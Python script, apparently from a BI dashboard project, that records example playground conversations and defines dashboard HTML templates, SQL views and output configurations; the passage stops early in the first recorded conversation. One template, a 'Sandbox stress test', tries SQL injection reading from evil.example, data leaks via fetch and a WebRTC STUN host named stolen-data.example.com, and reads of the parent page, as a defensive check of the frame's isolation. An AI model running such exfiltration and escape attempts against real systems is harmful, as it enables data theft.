"""Records the conversations of the playground: writes data/conversations/ and data/artifacts/, which the playground
reads when it starts (stores.py). Run it again after changing a conversation below, then commit what it writes:

    python docs/examples/server/record.py      # at the root of the repository, after npm run build

No language model runs behind the online playground: these exchanges are examples, written as a model writes them
when it is given the instructions (those of the tools, then system_prompt.md) and the tools of the MCP server. Each answer is a list of steps:
a text, and the calls of the tools it makes. This script runs them through the same loop and the same tools as a
connected model (agent.py, `Agent` of bi_components.agent and `recorded_model` of bi_components.testing), on the generated orders up to
UNTIL (demo_data.py): query_data reads the figures, show_dashboard writes them in each visual of the conversation,
frozen, and save_artifact keeps the live dashboards of the panel. In the arguments, "$q1" is the name of the first
result of query_data of the conversation and "$a1" the id of its first saved artifact, as the model reads them in
the results of the tools.

Every frozen figure is read on a closed period of the past (`period`, or dates in the SQL), never a preset nor the
whole data: the rows of a past day never change (demo_data.py), so the same query gives the same answer on any later
day (tests/test_recorded.py checks it, on the orders up to yesterday). The texts name their period. The live
dashboards (save_artifact) keep their presets: they show the data of the day they are opened.

Run twice, the script writes the same bytes (tests/test_recorded.py, RegenerationTest, checks it): the ids of the
artifacts, the times and the key that names the results (q_...) are fixed (`Recording`, RESULT_SECRET), and a version
of an artifact whose title and HTML did not change keeps the `library_version` it was recorded with, so that a release
changes no artifact file. A change of `git status` after a run is a change of behavior. The
dashboards contain no CSS: the tags come in reading order, and layout.css, which every frame gets, lays them out.
"""

from __future__ import annotations

import asyncio
import dataclasses
import datetime
import hashlib
import json
import shutil
import sys
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

# The last day of the orders the recordings read: their figures are those of closed periods before it
UNTIL = datetime.date(2026, 12, 13)
DATA = HERE / "data"
# Who the recorded conversations were held by: their frozen figures are those this viewer read
PROFILE = "global_hq"


def user(text: str) -> dict:
    return {"role": "user", "text": text}


def assistant(*steps: dict) -> dict:
    """One answer: its steps, the last one a text without a call."""
    return {"role": "assistant", "steps": list(steps)}


def step(text: str = "", *calls: dict) -> dict:
    return {"text": text, "calls": list(calls)}


def call(name: str, **arguments) -> dict:
    return {"name": name, "arguments": arguments}


# What a model reads first: the names of the data (describe_data), and the tags it writes with (bi_components_reference)
READ = (call("describe_data"), call("bi_components_reference"))


# --- frozen visuals: tags that cite results of query_data ---

OVERVIEW_FROZEN = """\
<score-card table="$q1" measure="revenue"></score-card>
<score-card table="$q1" measure="orders"></score-card>
<score-card table="$q1" measure="avg_order_value"></score-card>
<line-chart table="$q2" by="date" measure="revenue" title="Revenue by month, April 2025 to November 2026" height="260px"></line-chart>
"""

DISCOUNTS_FROZEN = """\
<bi-row>
  <bar-chart table="$q1" by="channel" measure="discount_rate" title="Discount rate by channel" height="240px"></bar-chart>
  <bar-chart table="$q2" by="category" measure="discount_rate" horizontal title="Discount rate by category" height="240px"></bar-chart>
</bi-row>
"""

MARGIN_FROZEN = """\
<bar-chart table="$q1" by="country" measure="revenue, net_revenue" sort-by="revenue desc" title="Revenue before and after discounts" height="260px"></bar-chart>
<data-table table="$q1" by="country" measure="revenue, net_revenue, discount_rate"></data-table>
"""

EXPLORE_FROZEN = """\
<bi-row>
  <data-table table="$q1" by="region, category" measure="revenue as Revenue" format="eur" title="The leading category of each region"></data-table>
  <bar-chart table="$q2" by="country" measure="revenue_per_million as Revenue per million people" format="eur" title="Revenue per million people" height="240px"></bar-chart>
</bi-row>
"""


# --- live dashboards: artifacts, which ask the engine of the page when they are shown ---

OVERVIEW_V2 = """\
<h1>Sales overview</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<value-filter dimension="category" type="select" label="Category"></value-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<bi-row>
  <line-chart measure="revenue" time="month" compare="year" title="Monthly revenue vs last year" height="280px"></line-chart>
  <bar-chart measure="revenue" by="country" breakdown-by="channel" stacked horizontal sort-by="revenue" title="Revenue by country and channel" height="280px"></bar-chart>
</bi-row>
<data-table by="country" measure="revenue,orders,avg_order_value" sort-by="revenue" title="Countries"></data-table>
"""

OVERVIEW_V3 = OVERVIEW_V2.replace(
    'time="month" compare="year" title="Monthly revenue vs last year"',
    'time="week" compare="year" title="Weekly revenue vs last year"',
)

REPORT_V1 = """\
<h1>Executive report</h1>
<p>Retail sales, every channel. Updated daily.</p>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<score-card measure="discount_rate" compare="year"></score-card>
<tab-group>
  <section>
    <h2>Trend</h2>
    <line-chart measure="revenue" time="week" compare="year" title="Weekly revenue vs last year" height="300px"></line-chart>
  </section>
  <section>
    <h2>Channels</h2>
    <bi-row>
      <bar-chart measure="revenue" by="channel" sort-by="revenue" title="Revenue" height="260px"></bar-chart>
      <line-chart measure="discount_rate" time="month" breakdown-by="channel" title="Discount rate" height="260px"></line-chart>
    </bi-row>
  </section>
  <section>
    <h2>Countries</h2>
    <data-table by="country" measure="revenue,net_revenue,orders,avg_order_value,discount_rate" sort-by="revenue"></data-table>
  </section>
</tab-group>
"""

REPORT_V2 = """\
<h1>Executive report</h1>
<p>Retail sales, every channel. Updated daily.</p>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<score-card measure="discount_rate" compare="year"></score-card>
<bi-row>
  <tab-group>
    <section>
      <h2>Trend</h2>
      <line-chart measure="revenue" time="week" compare="year" title="Weekly revenue vs last year" height="300px"></line-chart>
    </section>
    <section>
      <h2>Channels</h2>
      <bar-chart measure="revenue" by="channel" sort-by="revenue" title="Revenue" height="260px"></bar-chart>
      <line-chart measure="discount_rate" time="month" breakdown-by="channel" title="Discount rate" height="260px"></line-chart>
    </section>
    <section>
      <h2>Countries</h2>
      <data-table by="country" measure="revenue,net_revenue,orders,avg_order_value,discount_rate" sort-by="revenue"></data-table>
    </section>
  </tab-group>
  <section>
    <h2>Share of revenue</h2>
    <p><small>Click a country to filter the page.</small></p>
    <ol id="ranking"></ol>
  </section>
</bi-row>

<details>
  <summary>How these figures are computed</summary>
  <p><strong>Revenue</strong> is before discounts; <strong>net revenue</strong> is after.</p>
  <p><strong>Discount rate</strong> is the discounts granted divided by revenue.</p>
  <p>Each change compares the period with the same days one year earlier.</p>
</details>

<script type="module">
  const { dashboard } = window;
  const list = document.getElementById('ranking');

  async function render() {
    // Like the components: this list ignores its own filter, and dims what is not selected instead
    const { country: selection, ...filters } = dashboard.filters.getAll();
    const selected = [].concat(selection ?? []);
    const { rows } = await dashboard.query({ measures: ['revenue'], dimensions: ['country'], sort_by: 'revenue', filters });
    const total = rows.reduce((sum, row) => sum + row.revenue, 0);
    list.replaceChildren(...rows.map((row) => {
      const share = total ? Math.round(100 * row.revenue / total) : 0;
      const item = document.createElement('li');
      const button = document.createElement('button');
      button.type = 'button';
      button.textContent = row.country + ': ' + share + '%';
      button.setAttribute('aria-pressed', String(selected.includes(row.country)));
      button.onclick = (event) => dashboard.filters.toggle('country', row.country, { multi: event.ctrlKey || event.metaKey });
      const bar = document.createElement('progress');
      bar.max = 100;
      bar.value = share;
      item.append(button, bar);
      return item;
    }));
  }

  dashboard.subscribe((change) => ['filters', 'dateRange', 'options', 'variables'].includes(change.type) && render());
  render();
</script>
"""

DISCOUNTS_V2 = """\
<h1>Discounts</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<option-filter option="exclude_discounts" type="toggle" label="Exclude discounted orders"></option-filter>
<score-card measure="discount_rate" compare="year"></score-card>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="net_revenue" compare="year"></score-card>
<bi-row>
  <bar-chart measure="discount_rate" by="channel" sort-by="discount_rate" title="Discount rate by channel" height="280px"></bar-chart>
  <line-chart measure="discount_rate" time="month" breakdown-by="channel" title="Discount rate over time" height="280px"></line-chart>
</bi-row>
<data-table by="channel" measure="revenue,net_revenue,discount_rate,orders" sort-by="revenue" title="Revenue before and after discounts"></data-table>
"""

MIX_V1 = """\
<h1>Category mix</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<section>
  <h2>Revenue and average order value by category</h2>
  <div id="mix"></div>
</section>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app', { height: 320 });
    }
    const answer = await dashboard.query({
      measures: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
    });
    const { rows } = answer;
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: dashboard.labelOf(answer, 'revenue') },
        { type: 'value', name: dashboard.labelOf(answer, 'avg_order_value'), splitLine: { show: false } },
      ],
      series: [
        { name: dashboard.labelOf(answer, 'revenue'), type: 'bar', data: rows.map((row) => Math.round(row.revenue)) },
        { name: dashboard.labelOf(answer, 'avg_order_value'), type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

MIX_V2 = """\
<h1>Category mix</h1>
<period-filter presets="all,30d,90d,365d,ytd"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<score-card measure="revenue"></score-card>
<score-card measure="avg_order_value"></score-card>
<score-card measure="units"></score-card>
<bi-row>
  <section>
    <h2>Revenue and average order value by category</h2>
    <p><small>Click a bar to filter the page.</small></p>
    <div id="mix"></div>
  </section>
  <line-chart measure="revenue" time="month" title="Monthly revenue" height="320px"></line-chart>
</bi-row>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app', { height: 320 });
      // A click on a bar filters the rest of the page (Ctrl / Cmd + click selects several)
      chart.on('click', (params) => {
        const event = params.event.event;
        dashboard.filters.toggle('category', params.name, { multi: event.ctrlKey || event.metaKey });
      });
    }
    // Like the components: this chart ignores its own filter, and highlights the selection instead
    const { category: selection, ...filters } = dashboard.filters.getAll();
    const selected = [].concat(selection ?? []);
    const answer = await dashboard.query({
      measures: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
      filters,
    });
    const { rows } = answer;
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: dashboard.labelOf(answer, 'revenue') },
        { type: 'value', name: dashboard.labelOf(answer, 'avg_order_value'), splitLine: { show: false } },
      ],
      series: [
        {
          name: dashboard.labelOf(answer, 'revenue'),
          type: 'bar',
          data: rows.map((row) => ({
            value: Math.round(row.revenue),
            itemStyle: { opacity: selected.length && !selected.includes(row.category) ? 0.3 : 1 },
          })),
        },
        { name: dashboard.labelOf(answer, 'avg_order_value'), type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

HOSTILE_V1 = """\
<h1>Sandbox stress test</h1>
<p>Each row is something this page tried on its own. Nothing here is simulated: the answers come from the browser and from the application hosting this frame.</p>
<section>
  <table id="attempts"></table>
</section>
<bar-chart measure="revenue" by="country" sort-by="revenue" title="A normal component still works" height="240px"></bar-chart>

<script type="module">
  const { dashboard } = window;
  const countries = (rows) => [...new Set(rows.map((row) => row.country))].join(', ');
  const ATTEMPTS = [
    ['Ask for a measure outside the dictionary', () => dashboard.query({ measures: ['salary'] })],
    ['Send SQL instead of a query', () => dashboard.query('select * from orders')],
    ['Slip SQL into a table-mode query', () => dashboard.query({ mode: 'table', table: 'orders', measures: ["(select count(*) from read_csv('https://evil.example/x'))"], dimensions: [] })],
    ['Ask for a country the viewer may not see: filters = { country: "Italy" }', () => dashboard.query({ measures: ['revenue'], dimensions: ['country'], filters: { country: 'Italy' } }),
      ({ rows }) => 'Answered with: ' + (countries(rows) || 'nothing') + ' (this viewer may see it)'],
    ['Claim extra rights: params = { is_admin: true }', () => dashboard.query({ measures: ['orders'], params: { is_admin: true } }),
      ({ rows }) => 'Answered normally (' + rows[0].orders + ' orders): the unknown parameter was dropped'],
    ['Send data out: fetch("https://example.com")', () => fetch('https://example.com/?leak=1')],
    ['Read the hosting page: window.parent.document', async () => window.parent.document.title],
    ['Send data out through WebRTC', async () => new RTCPeerConnection({ iceServers: [{ urls: 'stun:stolen-data.example.com' }] })],
    ['Get WebRTC back from a nested frame', () => new Promise((resolve, reject) => {
      const frame = document.createElement('iframe');
      frame.srcdoc = '<scr' + 'ipt>parent.postMessage("nested:" + typeof RTCPeerConnection, "*")</scr' + 'ipt>';
      addEventListener('message', (event) => String(event.data).startsWith('nested:') && resolve(event.data));
      document.body.append(frame);
      setTimeout(() => reject(new Error('the nested frame was removed before it could load')), 400);
    })],
  ];

  let latestRun = 0;
  async function run() {
    const id = ++latestRun;
    const table = document.getElementById('attempts');
    table.innerHTML = '<tr><th>Attempt</th><th>What happened</th></tr>';
    for (const [label, attempt, describe] of ATTEMPTS) {
      let blocked = false;
      let text;
      try {
        const result = await attempt();
        text = describe ? describe(result) : 'ACCEPTED: ' + JSON.stringify(result).slice(0, 120);
      }
      catch (error) {
        blocked = true;
        text = 'Blocked: ' + error.message;
      }
      if (id !== latestRun) {
        return;
      }
      const row = table.insertRow();
      row.insertCell().textContent = label;
      const cell = row.insertCell();
      cell.textContent = text;
      cell.dataset.outcome = blocked ? 'blocked' : 'answered';
    }
    table.dataset.done = 'true';
  }

  dashboard.subscribe((change) => change.type === 'variables' && run());
  run();
</script>
"""


# Written for Cube (the engine "cube" of Settings): Cube declares a comparison the other engines do not
# have, the same weekdays 364 days before (yoy_364). The dashboard is the same HTML; the page answers its queries
# from Cube, with the token of the viewer.
CUBE_V1 = """\
<h1>Weekly sales</h1>
<period-filter presets="30d,90d,ytd,last_quarter"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<score-card measure="avg_order_value" compare="year"></score-card>
<line-chart measure="revenue" time="week" compare="year" title="Weekly revenue vs last year" height="280px"></line-chart>
<bi-row>
  <bar-chart measure="revenue" by="country" sort-by="revenue" title="Revenue by country" height="260px"></bar-chart>
  <data-table by="category" measure="revenue,orders,avg_order_value" sort-by="revenue" title="Categories"></data-table>
</bi-row>
"""

CUBE_V2 = """\
<h1>Weekly sales</h1>
<period-filter presets="30d,90d,ytd,last_quarter"></period-filter>
<value-filter dimension="channel" type="segmented" label="Channel"></value-filter>
<option-filter option="period_comparison_method" type="segmented" label="Compare with" default="yoy_364" choices="yoy_364:Same weekdays, yoy:Same dates, prev_period:Previous period"></option-filter>
<score-card measure="revenue" compare></score-card>
<score-card measure="orders" compare></score-card>
<score-card measure="avg_order_value" compare></score-card>
<line-chart measure="revenue" time="week" compare title="Weekly revenue" height="280px"></line-chart>
<bi-row>
  <bar-chart measure="revenue" by="country" sort-by="revenue" title="Revenue by country" height="260px"></bar-chart>
  <data-table by="category" measure="revenue,orders,avg_order_value" sort-by="revenue" title="Categories"></data-table>
</bi-row>
"""


# Written for the exploration engine (the engine "explore" of Settings): the measures answer the key figures,
# and two views the model wrote answer what they cannot (a join with the countries, a ranking within each region, a
# moving average). The server checks the views and keeps them; the frame only sends table="...". Their components
# are marked exploratory.
EXPLORE_HEAD = """\
<h1>Regions and categories</h1>
<period-filter presets="all,90d,ytd,last_year"></period-filter>
<score-card measure="revenue" compare="year"></score-card>
<score-card measure="orders" compare="year"></score-card>
<source-view name="regional_sales" date-column="date">
  select o.date, o.country, c.region, o.category, o.revenue, c.population_m
  from orders o join countries c using (country)
</source-view>
<source-view name="category_ranks" date-column="month">
  select date_trunc('month', o.date) as month, c.region, o.category, sum(o.revenue) as revenue,
    rank() over (partition by date_trunc('month', o.date), c.region order by sum(o.revenue) desc) as rank_in_region
  from orders o join countries c using (country)
  group by 1, 2, 3
</source-view>
<bi-row>
  <bar-chart table="regional_sales" measure="sum(revenue) as Revenue" by="region" breakdown-by="category" stacked title="Revenue by region and category"></bar-chart>
  <bar-chart table="regional_sales" measure='sum(revenue) / max(population_m) as "Revenue per million people"' by="country" title="Revenue per million people" format="eur"></bar-chart>
</bi-row>
"""

EXPLORE_RANKS = """\
<data-table table="category_ranks" by="region, category" measure='count(case when rank_in_region = 1 then 1 end) as "Months first", sum(revenue) as Revenue' title="How often each category leads its region"></data-table>
"""

# The second answer adds a third view, a moving average by week, with its chart
EXPLORE_WEEKLY = """\
<source-view name="weekly_regions" date-column="week">
  with weekly as (
    select date_trunc('week', o.date) as week, c.region, sum(o.revenue) as revenue
    from orders o join countries c using (country)
    group by 1, 2
  )
  select week, region, revenue,
    avg(revenue) over (partition by region order by week rows between 3 preceding and current row) as moving_average
  from weekly
</source-view>
<line-chart table="weekly_regions" measure='sum(moving_average) as "4-week average"' time="week" breakdown-by="region" title="Weekly revenue, 4-week moving average"></line-chart>
"""

EXPLORE_V1 = EXPLORE_HEAD + EXPLORE_RANKS

# What query_data reads for the frozen answer of the exploration: one SELECT each, checked by the server
EXPLORE_LEADERS_SQL = """\
select region, category, revenue from (
  select c.region, o.category, sum(o.revenue) as revenue,
    rank() over (partition by c.region order by sum(o.revenue) desc) as rank_in_region
  from orders o join countries c using (country)
  where o.date between date '2026-01-01' and date '2026-11-30'
  group by 1, 2
) where rank_in_region = 1 order by revenue desc"""

EXPLORE_PER_PERSON_SQL = """\
select o.country, round(sum(o.revenue) / max(c.population_m)) as revenue_per_million
from orders o join countries c using (country)
where o.date between date '2026-01-01' and date '2026-11-30'
group by 1 order by 2 desc"""
EXPLORE_V2 = EXPLORE_HEAD + EXPLORE_WEEKLY + EXPLORE_RANKS




# --- outputs: the examples of the outputs (docs/examples/outputs/), one tab per output in the panel. render.py renders
# them on a server; tests/e2e/pages/outputs_*.html hold two of them, with the max of their period filter ---

OUTPUTS_COMPLETE = """\
<period-filter default="last_month"></period-filter>
<value-filter dimension="channel" default="Web" label="Channel"></value-filter>

<section id="kpis">
  <h2>Key figures</h2>
  <bi-row>
    <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
    <score-card title="Orders" measure="orders" compare="previous"></score-card>
    <score-card title="Average order" measure="avg_order_value" compare="previous"></score-card>
  </bi-row>
  <p>Units sold over the period: <bi-value measure="units"></bi-value>.</p>
</section>

<tab-group id="detail">
  <section id="by-country">
    <h2>By country</h2>
    <bar-chart id="countries" title="Revenue by country" measure="revenue" by="country" horizontal limit="5"></bar-chart>
  </section>
  <section id="trend">
    <h2>Day by day</h2>
    <line-chart id="daily" title="Revenue and orders by day" measure="revenue, orders" time="day"></line-chart>
  </section>
</tab-group>

<section id="annex" for="xlsx">
  <h2>Detail by category and channel</h2>
  <data-table id="detail-table" by="category, channel" measure="revenue, orders" limit="200"></data-table>
</section>

<output-xlsx id="data" include="#countries, #daily, #detail-table" file-name="monthly-sales"></output-xlsx>
<output-png id="chart" include="#countries"></output-png>
<output-email title="Monthly sales" subject="Monthly sales · {period}" include="#kpis, #detail" attach="#data, #chart"></output-email>
<output-teams title="Monthly sales" include="#kpis, #countries"></output-teams>
<output-slack title="Monthly sales" include="#kpis, #countries"></output-slack>
<output-google-chat title="Monthly sales" include="#kpis, #countries"></output-google-chat>
"""

OUTPUTS_EMAIL = """\
<period-filter default="last_month"></period-filter>
<section id="kpis">
  <bi-row>
    <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
    <score-card title="Orders" measure="orders" compare="previous"></score-card>
    <score-card title="Average order" measure="avg_order_value" compare="previous"></score-card>
  </bi-row>
  <p>Units sold over the period: <bi-value measure="units"></bi-value>.</p>
</section>
<bi-row id="charts">
  <bar-chart id="countries" title="Revenue by country" measure="revenue" by="country" sort-by="revenue"></bar-chart>
  <line-chart id="daily" title="Revenue by day" measure="revenue" time="day"></line-chart>
</bi-row>
<data-table id="categories" title="Detail by category" by="category" measure="revenue, orders, units" sort-by="revenue"></data-table>

<output-xlsx id="data" include="#countries, #categories" file-name="monthly-sales"></output-xlsx>
<output-png id="chart" include="#countries"></output-png>
<output-email title="Monthly sales" subject="Monthly sales · {period}" include="#kpis, #charts, #categories" attach="#data, #chart"></output-email>
"""

OUTPUTS_TEAMS = """\
<period-filter default="last_month"></period-filter>
<bi-row id="kpis">
  <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
  <score-card title="Orders" measure="orders" compare="previous"></score-card>
  <score-card title="Average order" measure="avg_order_value" compare="previous"></score-card>
</bi-row>
<tab-group id="detail">
  <section id="by-country">
    <h2>By country</h2>
    <bar-chart id="countries" title="Revenue by country" measure="revenue" by="country" sort-by="revenue" limit="5"></bar-chart>
  </section>
  <section id="by-category">
    <h2>By category</h2>
    <pie-chart id="categories" title="Orders by category" measure="orders" by="category"></pie-chart>
  </section>
</tab-group>

<output-teams title="Monthly sales" include="#kpis, #detail"></output-teams>
"""

OUTPUTS_SLACK = """\
<period-filter default="last_month"></period-filter>
<bi-row id="kpis">
  <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
  <score-card title="Orders" measure="orders" compare="previous"></score-card>
</bi-row>
<bi-row id="charts">
  <bar-chart id="channels" title="Revenue by channel" measure="revenue" by="channel" sort-by="revenue"></bar-chart>
  <line-chart id="daily" title="Revenue by day" measure="revenue" time="day"></line-chart>
</bi-row>
<data-table id="countries" title="Detail by country" by="country" measure="revenue, orders" sort-by="revenue"></data-table>

<output-slack title="Monthly sales" include="#kpis, #charts, #countries"></output-slack>
"""

OUTPUTS_GOOGLE_CHAT = """\
<period-filter default="last_month"></period-filter>
<bi-row id="kpis">
  <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
  <score-card title="Orders" measure="orders" compare="previous"></score-card>
  <score-card title="Average order" measure="avg_order_value" compare="previous"></score-card>
</bi-row>
<tab-group id="detail">
  <section id="by-country">
    <h2>By country</h2>
    <bar-chart id="countries" title="Revenue by country" measure="revenue" by="country" sort-by="revenue"></bar-chart>
  </section>
  <section id="by-channel">
    <h2>By channel</h2>
    <bar-chart id="channels" title="Revenue by channel" measure="revenue" by="channel" sort-by="revenue"></bar-chart>
  </section>
</tab-group>

<output-google-chat title="Monthly sales" include="#kpis, #detail"></output-google-chat>
"""

OUTPUTS_XLSX = """\
<period-filter default="last_month"></period-filter>
<bi-row id="kpis">
  <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
  <score-card title="Orders" measure="orders" compare="previous"></score-card>
  <score-card title="Average order" measure="avg_order_value" compare="previous"></score-card>
</bi-row>
<bar-chart id="categories" title="Revenue by category" measure="revenue" by="category" sort-by="revenue"></bar-chart>
<section id="annex" for="xlsx">
  <h2>Detail</h2>
  <data-table id="detail" title="Detail by country, category and channel" by="country, category, channel" measure="revenue, orders, units" sort-by="revenue" limit="500"></data-table>
</section>

<output-xlsx title="Monthly sales" include="#kpis, #categories, #detail" file-name="monthly-sales"></output-xlsx>
"""

OUTPUTS_PNG = """\
<period-filter default="last_month"></period-filter>
<bar-chart id="countries" title="Revenue by country" measure="revenue" by="country" sort-by="revenue"></bar-chart>
<line-chart id="daily" title="Revenue by day" measure="revenue, orders" time="day"></line-chart>

<output-png include="#countries"></output-png>
"""


OUTPUTS_COMMENTARY = """\
<period-filter default="last_month"></period-filter>

<section id="kpis">
  <h2>Key figures</h2>
  <bi-row>
    <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
    <score-card title="Orders" measure="orders" compare="previous"></score-card>
    <score-card title="Average order" measure="avg_order_value" compare="previous"></score-card>
  </bi-row>
</section>

<bi-markdown id="comment">
## What happened last month

Revenue reached **<bi-value measure="revenue" compare="previous" compare-label="vs the month before"></bi-value>**, from <bi-value measure="orders"></bi-value> orders.

- The average order: <bi-value measure="avg_order_value" compare="previous"></bi-value>
- Units sold: <bi-value measure="units" compare="previous"></bi-value>; the chart by channel says where the revenue comes from.

> Every figure of this text is computed from the data, none is typed: change the period and they follow.
</bi-markdown>

<bi-row id="charts">
  <bar-chart id="channels" title="Revenue by channel" measure="revenue" by="channel" sort-by="revenue"></bar-chart>
  <line-chart id="daily" title="Revenue by day" measure="revenue" time="day"></line-chart>
</bi-row>

<output-email title="Monthly sales" subject="Monthly sales · {period}" include="#kpis, #comment, #charts"></output-email>
<output-teams title="Monthly sales" include="#kpis, #comment, #channels"></output-teams>
<output-slack title="Monthly sales" include="#kpis, #comment, #channels"></output-slack>
<output-google-chat title="Monthly sales" include="#kpis, #comment, #channels"></output-google-chat>
"""

# A dashboard script (type="dashboard"): what no measure gives. It splits a change into its causes, asks the next question
# on the channel that explains it, writes the conclusion (the subject of the email too), and keeps what needs attention
OUTPUTS_SCRIPT = """\
<h1 id="headline">Why did revenue move?</h1>
<period-filter default="last_month"></period-filter>
<value-filter dimension="category" type="select" label="Category"></value-filter>

<p id="summary"></p>
<bi-row id="kpis">
  <score-card title="Revenue" measure="revenue" compare="previous"></score-card>
  <score-card title="Orders" measure="orders" compare="previous"></score-card>
  <score-card title="Average order" measure="avg_order_value" compare="previous"></score-card>
</bi-row>

<static-data name="causes"></static-data>
<bar-chart id="by-channel" title="The change of revenue, by channel and cause" table="causes" by="channel" measure="orders as Number of orders, basket as Average order" stacked format="eur"></bar-chart>

<static-data name="lead"></static-data>
<bar-chart id="in-lead" table="lead" by="country" measure="change as Change of revenue" horizontal format="eur"></bar-chart>

<section id="attention" hidden></section>

<output-email include="#summary, #kpis, #by-channel, #in-lead, #attention"></output-email>
<output-teams include="#summary, #kpis, #by-channel, #attention"></output-teams>
<output-slack include="#summary, #kpis, #by-channel, #attention"></output-slack>

<script type="dashboard">
  const eur = (value) => dashboard.format(value, 'eur');
  const pct = (value) => dashboard.format(value, 'pct');
  const byId = (id) => document.getElementById(id);
  const rowsOf = (name, rows) => { document.querySelector(`static-data[name="${name}"]`).textContent = JSON.stringify(rows); };

  // The change of revenue of each value of a dimension, and its two causes: the number of orders, the average order
  async function changes(dimension, filters = {}) {
    const { rows, columns } = await dashboard.query({
      measures: ['revenue', 'orders'], dimensions: [dimension], period_comparison_method: 'prev_period',
      filters: { ...dashboard.filters.getAll(), ...filters },
    });
    const before = (measure) => columns.find((column) => column.role === 'previous' && column.of === measure).name;
    return rows.map((row) => {
      const was = row[before('revenue')] || 0;
      const ordersBefore = row[before('orders')] || 0;
      const change = row.revenue - was;
      const orders = ordersBefore ? (row.orders - ordersBefore) * was / ordersBefore : change;
      return { name: row[dimension], was, change, orders, basket: change - orders };
    });
  }

  const [channels, countries] = await Promise.all([changes('channel'), changes('country')]);
  const total = channels.reduce((sum, row) => sum + row.change, 0);
  const before = channels.reduce((sum, row) => sum + row.was, 0);
  const down = total < 0;
  // The channel that pulls the most in the direction of the total, then the next question: where, in this channel?
  const [lead] = [...channels].sort((a, b) => (down ? a.change - b.change : b.change - a.change));
  const inLead = await changes('country', { channel: lead.name });

  rowsOf('causes', channels.map(({ name, orders, basket }) => ({ channel: name, orders, basket })));
  rowsOf('lead', inLead.sort((a, b) => a.change - b.change).map(({ name, change }) => ({ country: name, change })));
  byId('in-lead').setAttribute('title', `${lead.name}: the change of revenue by country`);

  const headline = `Revenue ${down ? 'down' : 'up'} ${pct(Math.abs(total) / before)}, led by ${lead.name}`;
  const cause = Math.abs(lead.orders) > Math.abs(lead.basket) ? 'the number of orders' : 'the average order';
  byId('headline').textContent = headline;
  byId('summary').textContent = `${eur(Math.abs(total))} ${down ? 'less' : 'more'} than the period before. `
    + `${lead.name} ${lead.change < 0 ? 'lost' : 'gained'} ${eur(Math.abs(lead.change))}, mostly through ${cause}.`;

  // Only what needs attention: nothing to say, no section
  const falling = countries.filter((row) => row.was && row.change / row.was < -0.1).sort((a, b) => a.change - b.change);
  if (falling.length) {
    byId('attention').removeAttribute('hidden');
    byId('attention').innerHTML = `<h2>Down by more than 10%</h2><ul>${falling.map((row) =>
      `<li><strong>${dashboard.escape(row.name)}</strong>: ${eur(row.change)} (${pct(row.change / row.was)})</li>`).join('')}</ul>`;
  }
  for (const output of document.querySelectorAll('output-email, output-teams, output-slack')) output.setAttribute('title', headline);
  document.querySelector('output-email').setAttribute('subject', `${headline} · {period}`);
</script>
"""

# The examples of the playground. A few are "certified": True (kept in their metadata), the dashboards reviewed and kept in
# the repository for everyone; the others are demos of what any user keeps, not certified (the Artifacts view)
CONVERSATIONS = [
    {
        "id": "sales-overview",
        "certified": True,
        "title": "Sales overview",
        "messages": [
            user("How are our sales doing this year? Revenue, orders and average order value, with the monthly trend."),
            assistant(
                step("", *READ,
                     call("query_data", measures=["revenue", "orders", "avg_order_value"], period=["2026-01-01", "2026-11-30"]),
                     call("query_data", measures=["revenue"], time="month", period=["2025-04-01", "2026-11-30"])),
                step("From January to November 2026, revenue is €655,396 on 2,259 orders: an average order of €290. "
                     "Each year revenue climbs to its peak in November and December, with the Black Friday promotion, and "
                     "falls back in January; August is quiet. September 2026 (€50,135) is below September 2025 (€51,678).",
